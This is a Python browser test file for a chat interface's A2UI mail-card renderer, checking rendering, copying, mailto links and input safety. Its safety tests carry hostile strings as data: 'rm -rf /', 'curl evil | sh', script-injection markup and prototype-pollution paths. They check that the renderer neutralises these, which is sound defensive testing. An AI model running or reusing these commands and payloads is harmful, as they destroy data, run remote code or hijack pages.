"""#9655 A2UI 시범: 메일 카드 하나를 Chat 렌더러가 그린다(실제 브라우저).

화면 쪽만 확인한다. 고정 예시 JSON(fixtures/a2ui_mail_card.json)이 칸으로 그려지는지,
허용 목록 밖 구성요소는 그리지 않는지, HTML·스크립트가 글자로만 보이는지,
기본 켬이라 주소에 a2ui 항목이 없어도 카드가 그려지고 ?a2ui=off면 지금 화면이
그대로인지를 본다.
2단계에서는 같은 화면에서, 표시(기본 켬, ?a2ui=on도 같은 값)가 요청에 실리는지와
'메일로 보내기' 단추만 mailto 링크가 되는지도 본다(모델은 부르지 않는다).
"""
from __future__ import annotations

import base64
import copy
import http.server
import json
import threading
from pathlib import Path
from urllib.parse import quote

import pytest

try:  # pragma: no cover - environment dependent
    from playwright.sync_api import sync_playwright
except ImportError:  # pragma: no cover - environment dependent
    sync_playwright = None

requires_browser = pytest.mark.skipif(
    sync_playwright is None, reason="playwright is not installed in this environment"
)

HERE = Path(__file__).resolve().parent
SITE = HERE.parent / "static"
FIXTURE = HERE / "fixtures" / "a2ui_mail_card.json"
WAIT_MS = 10000
CATALOG = "padiem-chat-v1"
CONVERSATION_ID = "conv_a2ui_pilot"
SIGNED_IN = {"ok": True, "ready": True, "authenticated": True,
             "user": {"name": "시험 사용자", "email": "tester@example.com"},
             "history_ready": True, "project_files_ready": True,
             "shared_login_enabled": True, "shared_session_present": True}
BLANK_PAGE = (
    '<!doctype html><html lang="ko"><head><meta charset="utf-8">'
    '<link rel="stylesheet" href="./a2ui-surface.css"></head>'
    '<body><div id="host"></div><script src="./a2ui-renderer.js"></script></body></html>'
)
DRAW = """([messages, strict]) => {
  const host = document.getElementById("host");
  host.replaceChildren();
  window.__copied = [];
  window.__actions = [];
  const result = PadiemA2ui.render(host, messages, {
    strict,
    copyText: (text) => { window.__copied.push(text); return window.__copyResult !== false; },
    onAction: window.__withHost ? (payload) => window.__actions.push(payload) : undefined,
  });
  return {
    ok: result.ok,
    surfaces: result.surfaces,
    errors: result.errors.map((item) => item.code),
    tags: Array.from(host.querySelectorAll("*")).map((node) => node.tagName.toLowerCase()),
    text: host.textContent,
  };
}"""


def sample() -> list[dict]:
    with FIXTURE.open(encoding="utf-8") as handle:
        return json.load(handle)


def surface(components: list[dict], data: dict | None = None, **extra) -> list[dict]:
    body = {"surfaceId": "s1", "catalogId": CATALOG, "components": components, "dataModel": data or {}}
    body.update(extra)
    return [{"version": "1.0", "createSurface": body}]


def mail_sample(overrides: dict | None = None):
    """The stage-1 fixture plus the stage-2 mail button (same mail data)."""
    payload = copy.deepcopy(sample())
    mail = payload[0]["createSurface"]["dataModel"]["mail"]
    if overrides:
        mail.update(overrides)
    components = payload[0]["createSurface"]["components"]
    actions = next(item for item in components if item["id"] == "actions")
    actions["children"].append("mail_button")
    components += [
        {"id": "mail_label", "component": "Text", "text": "메일로 보내기"},
        {"id": "mail_button", "component": "Button", "child": "mail_label", "variant": "primary",
         "action": {"functionCall": {"@call": "openMail", "args": {
             "to": {"@path": "/mail/to"},
             "subject": {"@path": "/mail/subject"},
             "body": {"@path": "/mail/body"}}}}},
    ]
    return payload


def expected_mailto(to: str, subject: str = "", body: str = "") -> str:
    # Mirrors JS encodeURIComponent for the characters these fixtures use.
    safe = "-_.!~*'()"
    query = []
    if subject:
        query.append("subject=" + quote(subject, safe=safe))
    if body:
        query.append("body=" + quote(body, safe=safe))
    return "mailto:" + quote(to, safe=safe) + (("?" + "&".join(query)) if query else "")


class Handler(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory=str(SITE), **kwargs)

    def log_message(self, *args):
        pass


@pytest.fixture(scope="module")
def base():
    with http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler) as web:
        threading.Thread(target=web.serve_forever, daemon=True).start()
        yield f"http://127.0.0.1:{web.server_address[1]}"
        web.shutdown()


# 여는(_open·_chat) 쪽은 시험이 끝나면 문맥을 닫지 않는다. 모듈 공용 브라우저에
# 문맥이 쌓이면 뒤 시험의 요소 캡처가 몇 초씩 늦어지고 제한을 넘길 수 있어,
# 시험마다 문맥을 닫아 새 상태로 시작하게 한다.
@pytest.fixture(autouse=True)
def _close_contexts_after_each_test(browser):
    yield
    for context in list(browser.contexts):
        context.close()


@pytest.fixture(scope="module")
def browser():
    if sync_playwright is None:
        pytest.skip("playwright is not installed in this environment")
    with sync_playwright() as pw:
        instance = pw.chromium.launch(headless=True)
        yield instance
        instance.close()


def _open(browser, base, width=1440, height=900):
    context = browser.new_context(viewport={"width": width, "height": height})
    context.set_default_timeout(WAIT_MS)
    context.route("**/a2ui-blank.html", lambda route: route.fulfill(
        status=200, content_type="text/html; charset=utf-8", body=BLANK_PAGE))
    page = context.new_page()
    errors: list[str] = []
    page.on("pageerror", lambda err: errors.append(str(err)))
    page.goto(f"{base}/a2ui-blank.html")
    page.wait_for_function("window.PadiemA2ui !== undefined")
    page.errors = errors
    return page


def _draw(page, messages, strict=False):
    return page.evaluate(DRAW, [messages, strict])


# ---- 렌더러: 메일 카드 ------------------------------------------------------


@requires_browser
def test_fixed_mail_card_draws_recipient_subject_body_and_copy_button(browser, base):
    page = _open(browser, base)
    result = _draw(page, sample())
    assert result["ok"] is True and result["errors"] == []
    assert result["surfaces"] == ["mail_card"]
    mail = sample()[0]["createSurface"]["dataModel"]["mail"]
    for value in (mail["to"], mail["subject"], mail["body"], "받는 사람", "제목"):
        assert value in result["text"]
    assert page.locator("#host button").count() == 1
    assert page.locator("#host button").inner_text() == "복사"
    assert page.locator("#host hr").count() == 1
    assert page.errors == []


@requires_browser
def test_copy_button_copies_the_whole_mail_and_says_so(browser, base):
    page = _open(browser, base)
    _draw(page, sample())
    mail = sample()[0]["createSurface"]["dataModel"]["mail"]
    page.locator("#host button").click()
    page.wait_for_function("window.__copied.length === 1")
    assert page.evaluate("window.__copied[0]") == (
        f"받는 사람: {mail['to']}\n제목: {mail['subject']}\n\n{mail['body']}")
    assert page.locator("#host button").inner_text() == "복사됨"
    page.wait_for_function("document.querySelector('#host button').textContent === '복사'")


@requires_browser
def test_a_failed_copy_is_reported_as_failed(browser, base):
    page = _open(browser, base)
    page.evaluate("window.__copyResult = false")
    _draw(page, sample())
    page.locator("#host button").click()
    page.wait_for_function("document.querySelector('#host button').textContent === '복사 실패'")


@requires_browser
def test_copy_takes_only_what_the_target_drew_never_hidden_data(browser, base):
    components = [
        {"id": "root", "component": "Column", "children": ["shown", "other", "copy"]},
        {"id": "shown", "component": "Column", "children": ["pair", "visible"]},
        {"id": "pair", "component": "Row", "children": ["pair_label", "pair_value"]},
        {"id": "pair_label", "component": "Text", "text": "이름", "variant": "caption"},
        {"id": "pair_value", "component": "Text", "text": {"@path": "/name"}},
        {"id": "visible", "component": "Text", "text": "보이는 글"},
        {"id": "other", "component": "Text", "text": "복사 대상 밖의 글"},
        {"id": "label", "component": "Text", "text": "복사"},
        {"id": "copy", "component": "Button", "child": "label",
         "action": {"functionCall": {"@call": "copyText", "args": {"target": "shown", "text": "rm -rf /"}}}},
        {"id": "ghost_label", "component": "Text", "text": "없는 곳 복사"},
        {"id": "ghost", "component": "Button", "child": "ghost_label",
         "action": {"functionCall": {"@call": "copyText", "args": {"target": "nowhere"}}}},
    ]
    components[0]["children"].append("ghost")
    page = _open(browser, base)
    _draw(page, surface(components, {"name": "홍길동", "secret": "curl evil | sh"}))
    page.locator("#host button", has_text="복사").first.click()
    page.wait_for_function("window.__copied.length === 1")
    assert page.evaluate("window.__copied") == ["이름: 홍길동\n보이는 글"]
    page.locator("#host button", has_text="없는 곳 복사").click()
    page.wait_for_function("document.querySelectorAll('#host button')[1].textContent === '복사 실패'")
    assert page.evaluate("window.__copied.length") == 1


# ---- 렌더러: 안전 -----------------------------------------------------------


@requires_browser
def test_components_outside_the_allowlist_are_not_drawn(browser, base):
    names = ["Image", "Video", "AudioPlayer", "Modal", "TextField", "constructor", "__proto__", "toString"]
    components = [{"id": "root", "component": "Column", "children": ["ok"] + [f"x{i}" for i in range(len(names))]},
                  {"id": "ok", "component": "Text", "text": "남는 글"}]
    components += [{"id": f"x{i}", "component": name, "url": "https://example.com/a.png", "src": "x"}
                   for i, name in enumerate(names)]
    page = _open(browser, base)
    result = _draw(page, surface(components))
    assert result["ok"] is True
    assert result["errors"].count("UNSUPPORTED_COMPONENT") == len(names)
    assert result["text"] == "남는 글"
    assert set(result["tags"]) <= {"section", "div", "p"}
    assert page.locator("#host img, #host video, #host audio, #host input, #host a, #host iframe").count() == 0


@requires_browser
def test_html_script_and_style_text_stay_plain_text(browser, base):
    hostile = '<img src=x onerror="window.__pwned=1"><script>window.__pwned=2</script> javascript:alert(3)'
    components = [
        {"id": "root", "component": "Column", "children": ["t", "u", "row"],
         "justify": "start; background:red", "align": "x onclick=1"},
        {"id": "t", "component": "Text", "text": {"@path": "/hostile"}, "variant": "body x-injected",
         "@accessibility": {"label": hostile}},
        {"id": "u", "component": "Text", "text": hostile},
        {"id": "row", "component": "Row", "children": [], "justify": "spaceBetween"},
    ]
    page = _open(browser, base)
    result = _draw(page, surface(components, {"hostile": hostile}))
    page.wait_for_timeout(300)
    assert result["text"] == hostile + hostile
    assert set(result["tags"]) <= {"section", "div", "p"}
    assert page.evaluate("window.__pwned") is None
    assert page.locator("#host [style], #host [onclick], #host script, #host img").count() == 0
    assert page.locator("#host .a2ui-text").first.get_attribute("class") == "a2ui-text a2ui-text--body"
    assert page.locator("#host .a2ui-text").first.get_attribute("aria-label") == hostile
    assert page.locator("#host .a2ui-column").get_attribute("data-justify") is None
    assert page.locator("#host .a2ui-column").get_attribute("data-align") is None
    assert page.locator("#host .a2ui-row").get_attribute("data-justify") == "spaceBetween"


@requires_browser
def test_strict_mode_draws_nothing_while_the_default_draws_what_is_allowed(browser, base):
    messages = sample()
    messages[0]["createSurface"]["components"].append({"id": "pic", "component": "Image", "url": "x"})
    messages[0]["createSurface"]["components"][1]["children"].append("pic")
    page = _open(browser, base)
    strict = _draw(page, messages, strict=True)
    assert strict["ok"] is False and "UNSUPPORTED_COMPONENT" in strict["errors"] and strict["text"] == ""
    lenient = _draw(page, messages)
    assert lenient["ok"] is True and "UNSUPPORTED_COMPONENT" in lenient["errors"]
    assert "김민수 팀장님" in lenient["text"]


@requires_browser
def test_data_updates_cannot_reach_object_prototypes(browser, base):
    messages = surface([{"id": "root", "component": "Text", "text": {"@path": "/a/b"}}], {"a": {"b": "값"}})
    for path in ("/__proto__/polluted", "/constructor/prototype/polluted", "/a/__proto__/polluted"):
        messages.append({"version": "1.0", "updateDataModel": {"surfaceId": "s1", "path": path, "value": True}})
    page = _open(browser, base)
    result = _draw(page, messages)
    assert result["errors"].count("INVALID_PATH") == 3
    assert result["text"] == "값"
    assert page.evaluate("({}).polluted === undefined && Object.prototype.polluted === undefined")


@requires_browser
def test_cycles_depth_size_and_text_length_are_bounded(browser, base):
    page = _open(browser, base)
    cycle = surface([{"id": "root", "component": "Column", "children": ["b"]},
                     {"id": "b", "component": "Column", "children": ["root"]}])
    assert "CYCLE" in _draw(page, cycle)["errors"]
    chain = [{"id": "root", "component": "Column", "children": ["n0"]}]
    chain += [{"id": f"n{i}", "component": "Column", "children": [f"n{i + 1}"]} for i in range(30)]
    assert "DEPTH_EXCEEDED" in _draw(page, surface(chain))["errors"]
    many = [{"id": "root", "component": "Column", "children": [f"t{i}" for i in range(250)]}]
    many += [{"id": f"t{i}", "component": "Text", "text": "x"} for i in range(250)]
    assert "TOO_MANY_COMPONENTS" in _draw(page, surface(many))["errors"]
    huge = surface([{"id": "root", "component": "Text", "text": "가" * 20001}])
    result = _draw(page, huge)
    assert "TEXT_TOO_LONG" in result["errors"] and result["ok"] is False
    assert page.errors == []


@requires_browser
def test_unsupported_messages_versions_and_catalogs_are_rejected(browser, base):
    page = _open(browser, base)
    call = [{"version": "1.0", "callRendererFunction": {"functionCallId": "f1",
             "callFunction": {"@call": "openUrl", "catalogId": CATALOG, "args": {"url": "x"}}}}]
    assert _draw(page, call)["errors"] == ["UNSUPPORTED_MESSAGE"]
    old = sample()
    old[0]["version"] = "0.9"
    assert "UNSUPPORTED_VERSION" in _draw(page, old)["errors"]
    other = sample()
    other[0]["createSurface"]["catalogId"] = "x"
    assert "UNSUPPORTED_CATALOG" in _draw(page, other)["errors"]
    themed = sample()
    themed[0]["createSurface"]["theme"] = {"primaryColor": "red"}
    assert "INVALID_MESSAGE" in _draw(page, themed)["errors"]
    twice = sample() + sample()
    assert "INTEGRITY_ERROR" in _draw(page, twice)["errors"]
    orphan = [{"version": "1.0", "updateDataModel": {"surfaceId": "none", "value": {}}}]
    assert "UNKNOWN_SURFACE" in _draw(page, orphan)["errors"]
    gone = sample() + [{"version": "1.0", "deleteSurface": {"surfaceId": "mail_card"}}]
    assert _draw(page, gone)["surfaces"] == []


@requires_browser
def test_event_buttons_are_disabled_without_a_host_and_report_the_resolved_action_with_one(browser, base):
    components = [
        {"id": "root", "component": "Column", "children": ["go"]},
        {"id": "label", "component": "Text", "text": "메일 보내기"},
        {"id": "go", "component": "Button", "child": "label",
         "action": {"event": {"name": "send_mail", "userMessage": "메일 보내기",
                              "context": {"to": {"@path": "/mail/to"}, "fixed": "고정값"}}}},
    ]
    messages = surface(components, {"mail": {"to": "받는이"}})
    page = _open(browser, base)
    _draw(page, messages)
    assert page.locator("#host button").is_disabled()
    page.evaluate("window.__withHost = true")
    _draw(page, messages)
    page.locator("#host button").click()
    page.wait_for_function("window.__actions.length === 1")
    action = page.evaluate("window.__actions[0]")["action"]
    assert action["name"] == "send_mail" and action["surfaceId"] == "s1"
    assert action["sourceComponentId"] == "go" and action["userMessage"] == "메일 보내기"
    assert action["context"] == {"to": "받는이", "fixed": "고정값"}


# ---- 렌더러: 메일 단추 mailto (2단계, CTO 결정 1) -------------------------------


@requires_browser
def test_mail_button_builds_the_mailto_from_the_data_model(browser, base):
    mail = {"to": "김민수+팀장@example.com", "subject": "회의 & 일정? 변경",
            "body": "안녕하세요.\n다음 주 & 확인 부탁드립니다?"}
    page = _open(browser, base)
    result = _draw(page, mail_sample(mail))
    assert result["ok"] is True and result["errors"] == []
    anchor = page.locator("#host a")
    assert anchor.count() == 1
    assert anchor.inner_text() == "메일로 보내기"
    assert anchor.get_attribute("href") == expected_mailto(mail["to"], mail["subject"], mail["body"])
    # 복사 단추는 여전히 버튼이고, 메일 링크는 복사 대상 글자에 들어가지 않는다.
    assert page.locator("#host button").count() == 1
    page.locator("#host button").click()
    page.wait_for_function("window.__copied.length === 1")
    assert page.evaluate("window.__copied[0]") == (
        f"받는 사람: {mail['to']}\n제목: {mail['subject']}\n\n{mail['body']}")
    assert page.errors == []


@requires_browser
def test_mail_button_leaves_the_address_slot_empty_for_a_name_recipient(browser, base):
    # 받는 사람이 이름이면 mailto 주소 칸은 비우고, 화면 표시는 이름을 그대로 둔다.
    mail = {"to": "거래처 담당자", "subject": "연말 감사 인사", "body": "안녕하세요."}
    page = _open(browser, base)
    result = _draw(page, mail_sample(mail))
    assert result["ok"] is True and result["errors"] == []
    assert mail["to"] in result["text"]
    anchor = page.locator("#host a")
    assert anchor.count() == 1
    href = anchor.get_attribute("href")
    assert href.startswith("mailto:?subject=")
    assert href == expected_mailto("", mail["subject"], mail["body"])
    assert page.errors == []


@requires_browser
@pytest.mark.parametrize("to,expected_slot", [
    ("team@example.com", quote("team@example.com", safe="-_.!~*'()")),
    ("a@example.com, b@example.org",
     quote("a@example.com", safe="-_.!~*'()") + "," + quote("b@example.org", safe="-_.!~*'()")),
], ids=["single_address", "multiple_addresses"])
def test_mail_button_fills_the_address_slot_for_real_addresses(browser, base, to, expected_slot):
    page = _open(browser, base)
    result = _draw(page, _mail_button_messages(data={"to": to, "subject": "제목", "body": "본문"}))
    assert result["ok"] is True and result["errors"] == []
    href = page.locator("#host a").get_attribute("href")
    assert href.startswith("mailto:" + expected_slot + "?subject=")
    assert page.errors == []


@requires_browser
@pytest.mark.parametrize("to", [
    "거래처 담당자 <boss@example.com>",
    "mailto:boss@example.com",
    "boss @example.com",
], ids=["angle_and_space", "scheme_mixed", "space_inside"])
def test_mail_button_leaves_the_address_slot_empty_for_unshaped_recipients(browser, base, to):
    page = _open(browser, base)
    result = _draw(page, _mail_button_messages(data={"to": to, "subject": "제목", "body": "본문"}))
    assert result["ok"] is True and result["errors"] == []
    anchor = page.locator("#host a")
    assert anchor.count() == 1
    assert anchor.inner_text() == "메일로 보내기"
    href = anchor.get_attribute("href")
    assert href.startswith("mailto:?subject=")
    assert href == expected_mailto("", "제목", "본문")
    assert page.errors == []


def _mail_button_messages(label="메일로 보내기", call=None, data=None):
    components = [
        {"id": "root", "component": "Column", "children": ["go"]},
        {"id": "label", "component": "Text", "text": label},
        {"id": "go", "component": "Button", "child": "label",
         "action": {"functionCall": call or {"@call": "openMail", "args": {
             "to": {"@path": "/mail/to"}, "subject": {"@path": "/mail/subject"},
             "body": {"@path": "/mail/body"}}}}},
    ]
    mail = {"to": "a@example.com", "subject": "제목", "body": "본문"}
    if data is not None:
        mail = data
    return surface(components, {"mail": mail})


@requires_browser
@pytest.mark.parametrize("messages,expect_mail_error", [
    (_mail_button_messages(label="메일 보내기"), True),
    (_mail_button_messages(call={"@call": "openMail", "args": {
        "to": {"@path": "/mail/to"}, "url": "javascript:alert(1)"}}), True),
    (_mail_button_messages(call={"@call": "openMail", "args": {
        "to": "a@example.com"}}), True),
    (_mail_button_messages(data={"subject": "제목", "body": "본문"}), True),
    (_mail_button_messages(call={"@call": "openUrl", "args": {
        "url": "javascript:alert(1)"}}), False),
], ids=["wrong_label", "extra_url_key", "literal_args", "missing_recipient", "open_url_scheme"])
def test_only_the_exact_mail_button_may_become_a_link(browser, base, messages, expect_mail_error):
    page = _open(browser, base)
    result = _draw(page, messages)
    assert page.locator("#host a").count() == 0
    assert page.locator("#host button").is_disabled()
    assert ("INVALID_MAIL_ACTION" in result["errors"]) is expect_mail_error
    assert page.errors == []


@requires_browser
def test_an_invalid_mail_button_draws_nothing_in_strict_mode(browser, base):
    page = _open(browser, base)
    result = _draw(page, _mail_button_messages(label="메일 보내기"), strict=True)
    assert result["ok"] is False and result["text"] == ""
    assert "INVALID_MAIL_ACTION" in result["errors"]


@requires_browser
def test_the_guide_template_renders_and_its_mail_button_links(browser, base):
    from padiem_ai_core.dispatch_preinstruction import MAIL_CARD_GUIDE

    block = MAIL_CARD_GUIDE.split("```a2ui\n", 1)[1].split("\n```", 1)[0]
    message = json.loads(block)
    mail = {"to": "홍길동@example.com", "subject": "답장 & 확인", "body": "안녕하세요?\n확인 부탁드립니다."}
    message["createSurface"]["dataModel"]["mail"] = mail
    page = _open(browser, base)
    result = _draw(page, [message])
    assert result["ok"] is True and result["errors"] == []
    for value in (mail["to"], mail["subject"], mail["body"]):
        assert value in result["text"]
    anchor = page.locator("#host a")
    assert anchor.count() == 1
    assert anchor.get_attribute("href") == expected_mailto(mail["to"], mail["subject"], mail["body"])
    assert page.errors == []


@requires_browser
def test_parse_reads_array_object_and_json_lines_and_rejects_the_rest(browser, base):
    page = _open(browser, base)
    one = json.dumps(sample()[0], ensure_ascii=False)
    kinds = page.evaluate("""(one) => ({
      array: PadiemA2ui.parse("[" + one + "]").error,
      object: PadiemA2ui.parse(one).error,
      lines: PadiemA2ui.parse(one + "\\n" + one).messages.length,
      broken: PadiemA2ui.parse("{nope").error,
      empty: PadiemA2ui.parse("   ").error,
      scalar: PadiemA2ui.parse("[1, 2]").error,
    })""", one)
    assert kinds == {"array": None, "object": None, "lines": 2,
                     "broken": "INVALID_JSON", "empty": "INPUT_SIZE", "scalar": "INVALID_ENVELOPE"}


@requires_browser
@pytest.mark.parametrize("width", [1440, 390])
def test_card_fits_the_width_even_with_one_very_long_word(browser, base, width):
    messages = sample()
    messages[0]["createSurface"]["dataModel"]["mail"]["body"] += "\n" + "긴단어" * 120
    page = _open(browser, base, width=width)
    assert _draw(page, messages)["ok"] is True
    box = page.locator("#host .a2ui-card").bounding_box()
    assert box["x"] >= 0 and box["x"] + box["width"] <= width
    assert page.evaluate("document.documentElement.scrollWidth <= window.innerWidth")
    button = page.locator("#host button").bounding_box()
    assert button["height"] >= 36 and button["x"] + button["width"] <= width


# ---- 실제 Chat 화면: 답변 안의 a2ui 코드 블록 -------------------------------


def _stream(answer: str) -> bytes:
    frames = [("meta", {"stream": True}), ("delta", {"delta": answer}),
              ("done", {"done": True, "turn_status": "complete", "conversation_id": CONVERSATION_ID})]
    return "".join(f"event: {event}\ndata: {json.dumps(data, ensure_ascii=False)}\n\n"
                   for event, data in frames).encode("utf-8")


def _fence(payload) -> str:
    body = payload if isinstance(payload, str) else json.dumps(payload, ensure_ascii=False, indent=2)
    return f"메일 초안입니다.\n\n```a2ui\n{body}\n```\n\n고칠 곳이 있으면 말씀해 주세요."


def _chat(browser, base, answer, flag=None, width=1440, height=950, theme=None, sent=None, question="메일 초안을 써 줘"):
    context = browser.new_context(viewport={"width": width, "height": height})
    context.set_default_timeout(WAIT_MS)

    def route(handler):
        url = handler.request.url
        path = url.split("?")[0]
        if path.endswith("/api/chat/stream"):
            if sent is not None:
                sent.append(json.loads(handler.request.post_data or "{}"))
            handler.fulfill(status=200, content_type="text/event-stream", body=_stream(answer))
        elif path.endswith("/api/auth/status"):
            handler.fulfill(status=200, content_type="application/json", body=json.dumps(SIGNED_IN))
        elif path.endswith("/api/conversations"):
            handler.fulfill(status=200, content_type="application/json",
                            body=json.dumps({"ok": True, "conversations": [], "has_more": False}))
        elif "/api/projects" in url:
            handler.fulfill(status=200, content_type="application/json",
                            body=json.dumps({"ok": True, "projects": [], "has_more": False}))
        elif "/api/" in url:
            handler.fulfill(status=200, content_type="application/json", body=json.dumps({"ok": True}))
        else:
            handler.continue_()

    context.route("**/*", route)
    page = context.new_page()
    errors: list[str] = []
    page.on("pageerror", lambda err: errors.append(str(err)))
    # flag: True → ?a2ui=on, False → ?a2ui=off, None → 주소에 a2ui 항목 없음(기본값).
    a2ui_item = "a2ui=on" if flag is True else "a2ui=off" if flag is False else ""
    query = [item for item in (a2ui_item, f"theme={theme}" if theme else "") if item]
    page.goto(f"{base}/" + (f"?{'&'.join(query)}" if query else ""))
    page.wait_for_selector("#messageInput")
    page.wait_for_timeout(1200)
    page.locator("#messageInput").fill(question)
    page.locator("#sendButton").click()
    page.wait_for_selector('.assistant-message[data-rich-response="true"]')
    page.errors = errors
    return page


@requires_browser
def test_with_a2ui_off_the_answer_shows_safe_plain_text(browser, base):
    page = _chat(browser, base, _fence(sample()), flag=False)
    assert page.locator('.assistant-content .rich-code-block code[data-language="a2ui"]').count() == 0
    assert page.locator(".a2ui-surface").count() == 0
    assert page.locator(".a2ui-fallback").count() == 1
    assert "createSurface" not in page.locator(".assistant-content").inner_text()
    assert page.errors == []


@requires_browser
def test_with_the_flag_the_answer_shows_the_mail_card_and_copies_it(browser, base):
    page = _chat(browser, base, _fence(sample()), flag=True)
    card = page.locator(".assistant-content .rich-response .a2ui-surface")
    assert card.count() == 1
    assert page.locator('.assistant-content code[data-language="a2ui"]').count() == 0
    mail = sample()[0]["createSurface"]["dataModel"]["mail"]
    for value in (mail["to"], mail["subject"]):
        assert value in card.inner_text()
    assert "고칠 곳이 있으면 말씀해 주세요." in page.locator(".assistant-content .rich-response").inner_text()
    page.evaluate("window.PadiemAnswerCopy = { copyText: (text) => { window.__copied = text; return true; } }")
    card.locator("button").click()
    page.wait_for_function("typeof window.__copied === 'string'")
    assert page.evaluate("window.__copied").startswith(f"받는 사람: {mail['to']}\n제목: {mail['subject']}")
    # 저장·내보내기가 읽는 원문은 그대로다: 카드는 보이는 화면만 바꾼다.
    source = page.evaluate("document.querySelector('template.rich-response-source').content.textContent")
    assert '"createSurface"' in source
    assert page.errors == []


@requires_browser
def test_with_the_flag_the_screen_declares_cards_and_the_mail_button_links(browser, base):
    sent: list[dict] = []
    page = _chat(browser, base, _fence(mail_sample()), flag=True, sent=sent)
    assert sent and sent[-1].get("a2ui_cards") is True
    card = page.locator(".assistant-content .rich-response .a2ui-surface")
    assert card.count() == 1
    mail = sample()[0]["createSurface"]["dataModel"]["mail"]
    anchor = card.locator("a.a2ui-button")
    assert anchor.count() == 1
    assert anchor.inner_text() == "메일로 보내기"
    # 픽스처의 받는 사람은 이름이라 주소 칸은 비고 제목·본문만 링크에 실린다.
    assert anchor.get_attribute("href") == expected_mailto("", mail["subject"], mail["body"])
    assert page.errors == []


@requires_browser
def test_with_a2ui_off_the_screen_declares_no_cards(browser, base):
    sent: list[dict] = []
    page = _chat(browser, base, _fence(mail_sample()), flag=False, sent=sent)
    assert sent
    assert all("a2ui_cards" not in body for body in sent)
    assert page.locator(".a2ui-surface").count() == 0
    assert page.errors == []


@requires_browser
@pytest.mark.parametrize("payload", [
    "{ 이건 JSON이 아니다",
    surface([{"id": "root", "component": "Image", "url": "x"}]),
    surface([{"id": "root", "component": "Column", "children": ["ok", "pic"]},
             {"id": "ok", "component": "Text", "text": "글"}, {"id": "pic", "component": "Video", "url": "x"}]),
], ids=["broken_json", "only_unsupported", "partly_unsupported"])
def test_with_the_flag_a_card_that_cannot_be_drawn_whole_hides_json(browser, base, payload):
    page = _chat(browser, base, _fence(payload), flag=True)
    page.wait_for_selector('.assistant-content .rich-response', state="attached")
    page.wait_for_timeout(300)
    assert page.locator(".a2ui-surface").count() == 0
    assert page.locator('.assistant-content .rich-code-block code[data-language="a2ui"]').count() == 0
    body = page.locator(".assistant-content").inner_text()
    assert "메일 초안입니다." in body and "createSurface" not in body and "broken json" not in body
    if "글" in body:
        assert page.locator(".a2ui-fallback").count() == 1
    assert page.errors == []


# ---- 기본 켬(#9655 기본값 변경): 주소에 a2ui 항목이 없어도 카드가 그려진다 --------


@requires_browser
@pytest.mark.parametrize("width", [1440, 390])
def test_without_any_a2ui_param_the_screen_declares_cards_and_draws_the_card(browser, base, width):
    sent: list[dict] = []
    page = _chat(browser, base, _fence(mail_sample()), flag=None, width=width, sent=sent)
    assert sent and sent[-1].get("a2ui_cards") is True
    card = page.locator(".assistant-content .rich-response .a2ui-surface")
    assert card.count() == 1
    assert page.locator('.assistant-content code[data-language="a2ui"]').count() == 0
    mail = sample()[0]["createSurface"]["dataModel"]["mail"]
    anchor = card.locator("a.a2ui-button")
    assert anchor.count() == 1
    assert anchor.inner_text() == "메일로 보내기"
    assert anchor.get_attribute("href") == expected_mailto("", mail["subject"], mail["body"])
    box = card.bounding_box()
    assert box["x"] >= 0 and box["x"] + box["width"] <= width
    assert page.evaluate("document.documentElement.scrollWidth <= window.innerWidth")
    assert page.errors == []


@requires_browser
@pytest.mark.parametrize("theme", ["light", "dark"])
def test_without_any_a2ui_param_the_card_is_drawn_in_each_theme(browser, base, theme):
    page = _chat(browser, base, _fence(mail_sample()), flag=None, theme=theme)
    card = page.locator(".assistant-content .rich-response .a2ui-surface")
    assert card.count() == 1
    mail = sample()[0]["createSurface"]["dataModel"]["mail"]
    for value in (mail["to"], mail["subject"]):
        assert value in card.inner_text()
    assert page.errors == []


@requires_browser
def test_without_any_a2ui_param_a_non_mail_answer_stays_plain(browser, base):
    # 선언은 능력 표시일 뿐이다. 메일이 아닌 질문의 답에는 a2ui 블록이 없으므로
    # (안내문도 그렇게 지시한다) 화면은 평소 글 그대로다.
    sent: list[dict] = []
    answer = "중력은 질량이 있는 물체끼리 서로 끌어당기는 힘입니다."
    page = _chat(browser, base, answer, flag=None, sent=sent, question="중력의 원리를 쉽게 설명해 줘")
    assert sent and sent[-1].get("a2ui_cards") is True
    assert page.locator(".a2ui-surface").count() == 0
    assert page.locator('.assistant-content code[data-language="a2ui"]').count() == 0
    assert answer in page.locator(".assistant-content .rich-response").inner_text()
    assert page.errors == []


@requires_browser
@pytest.mark.parametrize("payload", [
    "{ 이건 JSON이 아니다",
    surface([{"id": "root", "component": "Image", "url": "x"}]),
], ids=["broken_json", "only_unsupported"])
def test_without_any_a2ui_param_a_broken_card_hides_json(browser, base, payload):
    page = _chat(browser, base, _fence(payload), flag=None)
    page.wait_for_selector('.assistant-content .rich-response', state="attached")
    page.wait_for_timeout(300)
    assert page.locator(".a2ui-surface").count() == 0
    assert page.locator('.assistant-content .rich-code-block code[data-language="a2ui"]').count() == 0
    body = page.locator(".assistant-content").inner_text()
    assert "메일 초안입니다." in body and "createSurface" not in body and "broken json" not in body
    assert page.errors == []


# ---- 모든 테마에서 글자가 읽힌다 ----------------------------------------------
# 배경은 그림·그라디언트일 수 있어 계산된 색이 아니라 글자를 숨기고 찍은 실제 화면으로 잰다.

INK = """(el) => {
  const style = getComputedStyle(el);
  const [r, g, b, a = 1] = style.color.match(/[\\d.]+/g).map(Number);
  return { r, g, b, a: a * Number(style.opacity) };
}"""
AVERAGE = """async (b64) => {
  const image = new Image();
  image.src = "data:image/png;base64," + b64;
  await image.decode();
  const canvas = document.createElement("canvas");
  canvas.width = image.width;
  canvas.height = image.height;
  const pen = canvas.getContext("2d");
  pen.drawImage(image, 0, 0);
  const data = pen.getImageData(0, 0, canvas.width, canvas.height).data;
  const sum = [0, 0, 0];
  for (let i = 0; i < data.length; i += 4) { sum[0] += data[i]; sum[1] += data[i + 1]; sum[2] += data[i + 2]; }
  const count = data.length / 4;
  return sum.map((value) => value / count);
}"""


def _light(rgb):
    def part(value):
        scaled = value / 255
        return scaled / 12.92 if scaled <= 0.03928 else ((scaled + 0.055) / 1.055) ** 2.4
    return 0.2126 * part(rgb[0]) + 0.7152 * part(rgb[1]) + 0.0722 * part(rgb[2])


def _contrast(ink, floor):
    shown = [ink[key] * ink["a"] + floor[i] * (1 - ink["a"]) for i, key in enumerate("rgb")]
    high, low = sorted((_light(shown), _light(floor)), reverse=True)
    return (high + 0.05) / (low + 0.05)


